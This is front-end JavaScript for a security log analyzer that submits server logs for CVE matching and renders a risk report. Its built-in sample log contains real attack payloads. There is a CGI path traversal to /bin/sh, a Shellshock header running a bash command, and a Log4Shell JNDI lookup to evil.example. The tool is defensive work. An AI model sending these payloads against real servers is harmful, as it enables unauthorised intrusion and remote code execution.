const sampleLog = `192.0.2.18 - - [01/Jun/2026:00:12:44 +1000] "GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1" 404 498 "-" "curl/8.1"
192.0.2.18 - - [01/Jun/2026:00:12:45 +1000] "POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1" 404 721 "-" "() { :;}; /bin/bash -c 'id'"
198.51.100.77 - - [01/Jun/2026:00:13:02 +1000] "GET /login HTTP/1.1" 200 2412 "-" "Mozilla/5.0"
203.0.113.9 - - [01/Jun/2026:00:13:38 +1000] "GET /search?q=\${jndi:ldap://evil.example/a} HTTP/1.1" 400 312 "-" "Mozilla/5.0"`;

const $ = (selector) => document.querySelector(selector);
const elements = {
  statusLight: $("#statusLight"),
  statusText: $("#statusText"),
  fileInput: $("#fileInput"),
  fileLabel: $("#fileLabel"),
  loadSample: $("#loadSample"),
  logText: $("#logText"),
  topK: $("#topK"),
  topKLabel: $("#topKLabel"),
  useLlm: $("#useLlm"),
  analyze: $("#analyze"),
  riskBadge: $("#riskBadge"),
  lineCount: $("#lineCount"),
  evidenceCount: $("#evidenceCount"),
  matchCount: $("#matchCount"),
  report: $("#report"),
  matches: $("#matches"),
  evidence: $("#evidence"),
  tabs: document.querySelectorAll(".tab"),
  panels: document.querySelectorAll(".tab-panel")
};

elements.logText.value = sampleLog;

elements.topK.addEventListener("input", () => {
  elements.topKLabel.textContent = elements.topK.value;
});

elements.loadSample.addEventListener("click", () => {
  elements.logText.value = sampleLog;
  elements.fileLabel.textContent = "sample_apache_attack.log";
});

elements.fileInput.addEventListener("change", async (event) => {
  const file = event.target.files?.[0];
  if (!file) {
    return;
  }
  elements.fileLabel.textContent = file.name;
  elements.logText.value = await file.text();
});

elements.tabs.forEach((tab) => {
  tab.addEventListener("click", () => {
    elements.tabs.forEach((item) => item.classList.remove("active"));
    elements.panels.forEach((panel) => panel.classList.remove("active"));
    tab.classList.add("active");
    document.getElementById(tab.dataset.target).classList.add("active");
  });
});

elements.analyze.addEventListener("click", runAnalysis);

async function health() {
  try {
    const response = await fetch("/api/health");
    const data = await response.json();
    elements.statusLight.className = "ready";
    elements.statusText.textContent = data.llmAvailable
      ? `Ready - ${data.modelName}`
      : "Ready - local mode";
  } catch (error) {
    elements.statusLight.className = "error";
    elements.statusText.textContent = "Offline";
  }
}

async function runAnalysis() {
  const logText = elements.logText.value.trim();
  if (!logText) {
    renderError("Paste or upload log text first.");
    return;
  }

  elements.analyze.disabled = true;
  elements.analyze.textContent = "Analyzing...";
  try {
    const response = await fetch("/api/analyze", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        logText,
        topK: Number(elements.topK.value),
        useLlm: elements.useLlm.checked
      })
    });
    const data = await response.json();
    if (!response.ok) {
      throw new Error(data.error || "Analysis failed");
    }
    renderResult(data);
  } catch (error) {
    renderError(error.message);
  } finally {
    elements.analyze.disabled = false;
    elements.analyze.textContent = "Analyze";
  }
}

function renderResult(data) {
  elements.riskBadge.textContent = data.risk;
  elements.riskBadge.className = `risk-badge ${data.risk}`;
  elements.lineCount.textContent = data.line_count;
  elements.evidenceCount.textContent = data.evidence.length;
  elements.matchCount.textContent = data.matches.length;
  elements.report.className = "report";
  elements.report.innerHTML = markdownToHtml(data.report);
  elements.matches.innerHTML = data.matches.length
    ? data.matches.map(renderMatch).join("")
    : `<div class="report empty">No CVE matches found.</div>`;
  elements.evidence.textContent = data.evidence.length
    ? data.evidence.join("\n\n")
    : "No high-confidence evidence lines extracted.";
}

function renderMatch(match) {
  return `
    <section class="match-card">
      <header>
        <h3>${escapeHtml(match.cve_id)} - ${escapeHtml(match.title)}</h3>
        <span class="severity">${escapeHtml(match.severity)}</span>
      </header>
      <div class="scores">
        <span>Vector ${Number(match.vector_score).toFixed(4)}</span>
        <span>Keyword ${Number(match.keyword_score).toFixed(4)}</span>
        <span>Combined ${Number(match.combined_score).toFixed(4)}</span>
      </div>
      <p>${escapeHtml(match.recommendation)}</p>
    </section>
  `;
}

function renderError(message) {
  elements.riskBadge.textContent = "Error";
  elements.riskBadge.className = "risk-badge High";
  elements.report.className = "report";
  elements.report.innerHTML = `<h1>Analysis Error</h1><p>${escapeHtml(message)}</p>`;
}

function markdownToHtml(markdown) {
  const lines = markdown.split(/\r?\n/);
  const html = [];
  let inCode = false;
  let inList = false;

  for (const rawLine of lines) {
    const line = rawLine.trimEnd();
    if (line.startsWith("```")) {
      closeList();
      if (inCode) {
        html.push("</code></pre>");
        inCode = false;
      } else {
        html.push("<pre><code>");
        inCode = true;
      }
      continue;
    }

    if (inCode) {
      html.push(`${escapeHtml(rawLine)}\n`);
      continue;
    }

    if (line.startsWith("# ")) {
      closeList();
      html.push(`<h1>${inlineMarkdown(line.slice(2))}</h1>`);
    } else if (line.startsWith("## ")) {
      closeList();
      html.push(`<h2>${inlineMarkdown(line.slice(3))}</h2>`);
    } else if (line.startsWith("- ")) {
      if (!inList) {
        html.push("<ul>");
        inList = true;
      }
      html.push(`<li>${inlineMarkdown(line.slice(2))}</li>`);
    } else if (line.startsWith("> ")) {
      closeList();
      html.push(`<blockquote>${inlineMarkdown(line.slice(2))}</blockquote>`);
    } else if (line.trim()) {
      closeList();
      html.push(`<p>${inlineMarkdown(line)}</p>`);
    } else {
      closeList();
    }
  }
  closeList();
  return html.join("");

  function closeList() {
    if (inList) {
      html.push("</ul>");
      inList = false;
    }
  }
}

function inlineMarkdown(value) {
  return escapeHtml(value)
    .replace(/\*\*(.*?)\*\*/g, "<strong>$1</strong>")
    .replace(/`([^`]+)`/g, "<code>$1</code>");
}

function escapeHtml(value) {
  return String(value)
    .replaceAll("&", "&amp;")
    .replaceAll("<", "&lt;")
    .replaceAll(">", "&gt;")
    .replaceAll('"', "&quot;")
    .replaceAll("'", "&#039;");
}

health();
